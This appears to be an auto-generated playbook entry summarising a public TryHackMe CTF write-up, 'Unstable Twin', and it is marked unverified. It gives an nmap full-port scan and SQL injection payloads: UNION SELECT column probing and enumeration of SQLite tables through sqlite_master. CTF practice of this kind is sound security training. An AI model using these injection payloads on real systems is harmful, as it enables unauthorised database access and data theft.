# Unstable Twin

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7987AA6A0BB5074C`
> Repository: Slowdeb/Tryhackme
> Original path: Unstable Twin.md
> Source: https://github.com/Slowdeb/Tryhackme/blob/807db1d1d877ac045e0523a5e2aa5c4c3f273452/Unstable%20Twin.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** medium

## Description

Public write-up for Unstable Twin.

## Concept

Reproduce the documented solution for Unstable Twin and recover the flag.

## Objective

Reproduce the documented solution for Unstable Twin and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

nmap, gobuster, curl, python, strings, file, steghide, john, cyberchef

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
nmap -sV -sC -A -p- {target_ip} -oN nmap.txt -T4

-sV → Probe open ports to determine service
-sC → Scan using the default set of scripts
-p- → Scan all ports
-oN → Save the ouput of the scan in a file
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
1' UNION SELECT 1--+ '"
1' UNION SELECT 1,2--+ '"
1' UNION SELECT 1,2,3--+ '"
1' UNION SELECT 1,2,3,4--+ '"
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
payload = ["1' UNION SELECT 1, tbl_name FROM sqlite_master WHERE type='table' and tbl_name NOT like 'sqlite_%'--+ '"]
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
SELECT tbl_name FROM sqlite_master WHERE type='table' and tbl_name NOT like 'sqlite_%'
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
SELECT 1, tbl_name FROM sqlite_master WHERE type='table' and tbl_name NOT like 'sqlite_%'
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```bash
1' UNION SELECT 1, tbl_name FROM sqlite_master WHERE type='table' and tbl_name NOT like 'sqlite_%'--+ '
```

## Source

- Repository: `Slowdeb/Tryhackme`
- Path: `Unstable Twin.md`
- Commit: `807db1d1d877ac045e0523a5e2aa5c4c3f273452`
- URL: https://github.com/Slowdeb/Tryhackme/blob/807db1d1d877ac045e0523a5e2aa5c4c3f273452/Unstable%20Twin.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
